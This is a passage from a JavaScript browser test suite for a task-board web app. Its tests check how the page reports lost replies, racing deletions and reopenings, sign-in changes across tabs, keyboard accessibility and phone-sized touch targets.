    assert.equal((await answerTo("again")).choice, "b");
    return page;
  },

  async "why nothing was done is told also when the ask or the whole fold has left its place"() {
    base = await board("fresh");
    for (const id of ["one", "two", "gone"]) await settled(id);
    const page = await openTab();
    // While it is held the page doesn't learn what happens elsewhere.
    let line = null;
    let release;
    const hold = () => (line = new Promise((done) => (release = () => ((line = null), done(null)))));
    await page.intercept(`${base}/api/board*`, () => line);
    await page.load();
    await page.until("they are folded", folded("gone"));
    hold();
    await page.get("round.abort()");
    await board("delete", { id: "gone" });
    await open(page, "gone");
    await click(page, "gone", "Reopen");
    await reply(page, "Reopen");
    await page.until("it says why not", says("gone", "This ask is no longer on the board."));
    release();
    await page.until("an ask that is gone is none that can be deleted", `!${folded("gone")} && ${says("gone", "It was not reopened.")}`);
    assert.match(await page.get(FOLD), /^Ended asks\s+2/);
    await click(page, "gone", "Dismiss");

    hold();
    await page.get("round.abort(); announce('')");
    const signedIn = await board("signed-in");
    const { asks } = await (await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${signedIn}` } })).json();
    for (const { id, settledAt } of asks) assert.equal((await send(`asks/${id}/reopen`, { endedAt: settledAt }, signedIn)).status, 204);
    await press(page, "fold-delete");
    await reply(page, "Delete all 2");
    const kept = "2 asks have been reopened since, so they were not deleted.";
    await page.until("it says why not", shows(kept));
    assert.equal(await page.get(`document.getElementById("announcer").textContent`), "", "it says that something was deleted");
    release();
    await page.until("the fold has gone", `!${FOLD}`);
    assert(await page.get(shows(kept)), "the reason has gone with the fold");
    return page;
  },

  async "what a lost reply did is told by the board, not guessed"() {
    base = await board("fresh");
    for (const id of ["one", "two", "three", "four"]) await settled(id);
    for (const id of ["five", "six"]) {
      await push(id);
      await sendAnswer(id, { choice: "a" });
    }
    const page = await openTab();
    await page.load();
    await page.until("they are folded", folded("four"));
    for (const id of ["five", "six"]) await board("settle", { id });
    await page.until("these two have ended where they are", says("six", "Taken on by the agent"));
    const signedIn = await board("signed-in");
    let arrives = true;
    let release = () => {};
    let line = null;
    await page.intercept(`${base}/api/*`, async ({ url, postData }) => {
      if (url.includes("/api/board")) return line;
      const path = url.split("/api/")[1];
      if (arrives) assert((await send(path, JSON.parse(postData), signedIn)).ok);
      line = new Promise((done) => (release = () => ((line = null), done(null))));
      return "lost";
    });
    const unknown = "No reply from the board. Once it is back, this page shows whether it was done.";
    const lose = async (id, name, yes, meanwhile = () => {}) => {
      await open(page, id);
      await click(page, id, name);
      await reply(page, yes);
      await page.until("it doesn't say more than it knows", says(id, unknown));
      await meanwhile();
      release();
    };
    await lose("one", "Reopen", "Reopen");
    await page.until("it was reopened", tagged("one", "Reopened"));
    assert.equal(await page.get(says("one", unknown)), false);
    await lose("two", "Delete now", "Delete");
    await page.until("it was deleted", `!${card("two")}`);
    // It was reopened, but the page never sees it open: another device was faster.
    await lose("six", "Reopen", "Reopen", async () => {
      await sendAnswer("six", { choice: "b" });
      await board("settle", { id: "six" });
    });
    await page.until("it has the new answer", tagged("six", "Answered: Remove"));
    assert.equal(await page.get(says("six", "It was not done.")), false, "a reopening that was done");
    arrives = false;
    await lose("five", "Reopen", "Reopen");
    await page.until("it wasn't", says("five", "It was not done. Try again."));
    assert.equal(await page.get(folded("five")), false, "the reason is out of sight");
    // Later all of it happens elsewhere, between two readings of the board.
    line = new Promise((done) => (release = () => ((line = null), done(null))));
    await page.get("round.abort()");
    const { settledAt } = (await (await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${signedIn}` } })).json()).asks.find(({ id }) => id === "five");
    assert.equal((await send("asks/five/reopen", { endedAt: settledAt }, signedIn)).status, 204);
    await sendAnswer("five", { choice: "b" });
    await board("settle", { id: "five" });
    release();
    await page.until("it has the new answer", tagged("five", "Answered: Remove"));
    assert.equal(await page.get(says("five", "It was not done.")), false, "it was about the end before");
    for (const [name, yes] of [["Reopen", "Reopen"], ["Delete now", "Delete"]]) {
      await lose("three", name, yes);
      await page.until("it wasn't", says("three", "It was not done. Try again."));
    }
    await comeBack(page);
    await page.until("all are folded", `${folded("five")} && ${folded("six")}`);
    for (const [reached, then] of [[false, shows("Not deleted: 4. Try again.")], [true, `!${FOLD}`]]) {
      arrives = reached;
      await press(page, "fold-delete");
      await reply(page, "Delete all 4");
      await page.until("it doesn't say more than it knows", shows(unknown));
      release();
      await page.until("the board tells", `${then} && !${shows(unknown)}`);
    }
    assert.equal(await page.get(`document.getElementById("fold-problem").textContent`), "");
    return page;
  },

  async "a lost deletion of an ask that was reopened meanwhile says nothing on the open ask"() {
    base = await board("fresh");
    await settled("one");
    const page = await openTab();
    await page.load();
    await page.until("it is folded", folded("one"));
    const signedIn = await board("signed-in");
    await page.intercept(`${base}/api/asks/delete`, async ({ postData }) => {
      const { one } = JSON.parse(postData).asks;
      assert.equal((await send("asks/one/reopen", { endedAt: one }, signedIn)).status, 204);
      await page.until("the page knows", tagged("one", "Reopened"));
      return "lost";
    });
    await open(page, "one");
    await click(page, "one", "Delete now");
    await reply(page, "Delete");
    await page.until("the page knows", tagged("one", "Reopened"));
    await push("two");
    await page.until("the board was read since", card("two"));
    await new Promise((done) => setTimeout(done, 300));
    assert.equal(await page.get(`${card("one")}.querySelector("[role=alert]").textContent`), "");
    return page;
  },

  async "the line beside the fold goes when the owner goes on, and with the sign-in"() {
    base = await board("fresh");
    for (const id of ["one", "two"]) await settled(id);
    const page = await openTab();
    await page.load();
    await page.until("they are folded", folded("two"));
    const line = `document.getElementById("fold-problem").textContent`;
    const deleteAll = async () => {
      await press(page, "fold-delete");
      await reply(page, "Delete all 2");
    };
    await press(page, "fold-head");
    await board("stop");
    await deleteAll();
    await page.until("the connection is lost", shows("No connection."));
    await board("start");
    await page.until("the board tells", `${line} === "Not deleted: 2. Try again."`);
    await board("expire");
    await deleteAll();
    await page.until("the form shows", DOOR);
    await new Promise((done) => setTimeout(done, 300));
    assert.equal(await page.get(line), "", "it stands beside the form");
    await signIn(page, await board("key"));
    await page.until("they are folded", `${card("two")} && ${folded("two")}`);
    assert.equal(await page.get(line), "");

    await press(page, "fold-head");
    await board("stop");
    await deleteAll();
    await page.until("the connection is lost", shows("No connection."));
    await board("start");
    await page.until("the board tells", `${line} === "Not deleted: 2. Try again."`);
    for (const id of ["one", "two"]) {
      await open(page, id);
      await click(page, id, "Delete now");
      await reply(page, "Delete");
      await page.until("it is gone", `!${card(id)}`);
    }
    assert.equal(await page.get(line), "", "it is still asked for");
    return page;
  },

  async "a deletion that a newer sign-in overtook says so, and coming back to the tab doesn't take that away"() {
    base = await board("fresh");
    for (const id of ["three", "four"]) await settled(id);
    const page = await openTab();
    await page.load();
    await page.until("they are folded", folded("four"));
    const line = `document.getElementById("fold-problem").textContent`;
    // Another tab has signed in again, so this one shows no form.
    const own = await page.get(`localStorage.getItem("keelboard.sign-in")`);
    const other = await enter();
    await page.get(`localStorage.setItem("keelboard.sign-in", ${JSON.stringify(other)})`);
    assert.equal((await send("sign-out", { everywhere: false }, own)).status, 204);
    await press(page, "fold-head");
    await press(page, "fold-delete");
    await reply(page, "Delete all 2");
    await page.until("it says so", `${line} === "Nothing was deleted. Try again." && ${card("four")}`);
    // Switching to another app and back is no answer to it.
    await comeBack(page);
    await push("five");
    await page.until("the board was read since", card("five"));
    assert.equal(await page.get(line), "Nothing was deleted. Try again.");
    await answer(page, "five", "a");
    await page.until("the owner has gone on", `${line} === ""`);
    return page;
  },

  async "a deletion whose reply comes after a newer sign-in says what the board did"() {
    base = await board("fresh");
    const signedIn = await board("signed-in");
    for (const id of ["one", "two", "three", "four"]) await settled(id);
    const page = await openTab();
    await page.load();
    await page.until("they are folded", folded("four"));
    const line = `document.getElementById("fold-problem").textContent`;
    let done;
    await page.intercept(`${base}/api/asks/delete`, async ({ postData }) => {
      const body = done ? await (await send("asks/delete", JSON.parse(postData), signedIn)).text() : "";
      // As when another tab signs out and in again.
      const newer = JSON.stringify(await enter());
      await page.get(`localStorage.setItem("keelboard.sign-in", ${newer}); window.dispatchEvent(new StorageEvent("storage", { key: "keelboard.sign-in" }))`);
      return done ? { body } : "lost";
    });
    const deleteAll = async (count) => {
      await page.get(`document.getElementById("fold-body").hidden && document.getElementById("fold-head").click()`);
      await press(page, "fold-delete");
      await reply(page, `Delete all ${count}`);
    };
    done = false;
    await deleteAll(4);
    await page.until("the board tells", `${line} === "Not deleted: 4. Try again."`);
    // Somebody else deletes one, then all of them: the line follows.
    await board("delete", { id: "one" });
    await page.until("one less", `${line} === "Not deleted: 3. Try again."`);
    for (const id of ["two", "three", "four"]) await board("delete", { id });
    await page.until("nothing is left to try", `${line} === ""`);

    for (const id of ["five", "six"]) await settled(id);
    await comeBack(page);
    await page.until("they are folded", `${card("six")} && ${folded("six")}`);
    done = true;
    await deleteAll(2);
    await page.until("they are gone", `!${card("five")} && !${card("six")}`);
    await push("seven");
    await page.until("the board was read since", card("seven"));
    assert.equal(await page.get(line), "", "a deletion that was done is told as none");
    return page;
  },

  async "a text that is late is no longer so once another browser has reopened the ask"() {
    const page = await show(["one"]);
    await answer(page, "one", "a");
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    await open(page, "one");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type("only the small ones");
    await board("settle", { id: "one" });
    await page.until("it says so", says("one", "To send it, reopen the ask."));
    const signedIn = await board("signed-in");
    const { asks } = await (await fetch(`${base}/api/board`, { headers: { Authorization: `Bearer ${signedIn}` } })).json();
    assert.equal((await send("asks/one/reopen", { endedAt: asks[0].settledAt }, signedIn)).status, 204);
    await page.until("the text is back in its field", `${button("one", "Send answer")} && ${note("one")} === "only the small ones"`);
    assert.equal(await page.get(says("one", "was not sent")), false);
    return page;
  },

  async "one ask or all that are listed are deleted, after one question"() {
    base = await board("fresh");
    for (const id of ["one", "two", "three", "four"]) await settled(id);
    await push("five");
    const page = await openTab({ phone: true });
    await page.load();
    await page.until("they are folded", folded("four"));
    assert.equal(await page.get(`document.getElementById("fold-body").offsetParent`), null, "it is open");
    await page.tabTo("Ended asks");
    assert((await page.spoken()).some((n) => n.role === "button" && /^Ended asks 4$/.test(n.name) && n.expanded === false));
    await page.press("Enter");
    // The one that ended last comes first.
    const titles = `[...document.querySelectorAll("#fold-list .title")].map((t) => t.innerText).join()`;
    assert.equal(await page.get(titles), "Title four,Title three,Title two,Title one");

    await page.tabTo("Title four");
    await page.press("Enter");
    await page.tabTo("Delete now");
    await page.press("Enter");
    const told = "This can't be undone. The board's own backups keep them for up to 8 more days as a rule.";
    assert(await page.get(says("four", told)));
    assert((await page.spoken()).some((n) => n.role === "group" && n.name === "Delete this ask for good?"));
    await page.press("Escape");
    assert(await page.get(`Boolean(${card("four")})`));
    await page.tabTo("Delete now");
    await page.press("Enter");
    await page.press("Enter");
    assert(await page.get(`Boolean(${card("four")})`), "Enter twice was enough");
    await page.press("Tab");
    assert.equal(await page.focused(), "Delete");
    await page.press("Enter");
    await page.until("it is gone", `!${card("four")}`);
    assert.match(await page.focused(), /^Title three/, "the focus is lost");
    assert.equal(await page.get(`document.getElementById("announcer").textContent`), "Ask deleted.");

    await press(page, "fold-delete");
    const small = `[...document.querySelectorAll("#fold button")].filter((b) => b.offsetParent && b.offsetHeight < 44).length`;
    assert.equal(await page.get(small), 0, "too small for a thumb");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    assert(await page.get(`${FOLD}.includes("Delete these 3 asks for good?") && ${FOLD}.includes(${JSON.stringify(told)})`));
    await board("stop");
    await reply(page, "Delete all 3");
    await page.until("a failure is told", shows("No reply from the board. Once it is back, this page shows whether it was done."));
    assert.equal(await page.focused(), "Delete all 3");
    await board("start");
    await page.until("the board tells", shows("Not deleted: 3. Try again."));

    await press(page, "fold-delete");
    await page.get(`[...document.querySelectorAll(".confirm button")].find((b) => b.innerText === "Delete all 3").dispatchEvent(new MouseEvent("click", { detail: 2 }))`);
    await new Promise((done) => setTimeout(done, 200));
    assert.equal(await page.get(`document.querySelectorAll("#fold-list .card").length`), 3, "a double click was enough");
    // One more ends while the question is open: the owner hasn't been asked about that one.
    await sendAnswer("five", { choice: "b" });
    await board("settle", { id: "five" });
    await comeBack(page);
    await page.until("it is folded too", folded("five"));
    await reply(page, "Delete all 3");
    await page.until("the three are gone", `document.querySelectorAll(".card").length === 1`);
    assert.equal(await page.get(folded("five")), true);
    assert.match(await page.focused(), /^Ended asks/, "the focus is lost");
    await open(page, "five");
    await click(page, "five", "Delete now");
    await reply(page, "Delete");
    await page.until("the fold is gone with the last one", `!${FOLD}`);
    assert.equal(await page.focused(), "Board", "the focus is lost");
    assert(await page.get(shows("Nothing waits for you")));
    return page;
  },

  async "everything can be pressed with a thumb"() {
    const page = await show(["one", "two"], { phone: true });
    await page.get(`${card("one")}.querySelector("input").click()`);
    await click(page, "one", "Remove ask");
    const small = `[...document.querySelectorAll("button, .option")]
      .filter((b) => b.offsetParent && b.offsetHeight < 44).map((b) => b.innerText)`;
    assert.deepEqual(await page.get(small), []);
    assert.equal(await page.get(`getComputedStyle(document.querySelector("textarea")).fontSize`), "16px", "iOS zooms in");
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");

    const width = (id, part) => page.get(`Math.round(${card(id)}.querySelector("${part}").getBoundingClientRect().width)`);
    for (const long of ["many words ".repeat(40).trim(), "w".repeat(400)]) {
      await push("two", { options: [{ key: "a", label: long }] });
      if (!(await answerTo("two"))) await sendAnswer("two", { choice: "a" });
      await page.until("the whole option shows", tagged("two", `Answered: ${long}`));
      assert(await width("two", ".lines") >= await width("one", ".lines"), "the answer squeezes the title");
      const cut = `[...${card("two")}.querySelectorAll("h2 span, h2 bdi")].some((n) => n.scrollWidth > n.clientWidth && n.clientWidth)`;
      assert.equal(await page.get(cut), false, "text is cut");
      assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    }
    // The longest title a push takes.
    await push("two", { title: `Title two ${"w".repeat(890)}` });
    await page.until("the long title shows", says("two", "w".repeat(890)));
    assert.equal(await page.get("document.documentElement.scrollWidth"), 375, "scrolls sideways");
    return page;
  },
};

/** Only some, while working on them (README, Develop). */
const chosen = Object.entries(checks).filter(([name]) => name.includes(process.env.PAGE_CHECK ?? ""));
assert(chosen.length, "PAGE_CHECK names no check");

try {
  for (const [name, check] of chosen) {
    const page = await check().catch((cause) => {
      throw new Error(name, { cause });
    });
    for (const { url } of page.requests) assert(url.startsWith(base), `${name}: it loaded ${url}`);
    await page.close();
    console.log(`ok: ${name}`);
  }
  await browser.stop();
  process.exit(0);
} catch (cause) {
  console.error(cause);
  process.exit(1);
}
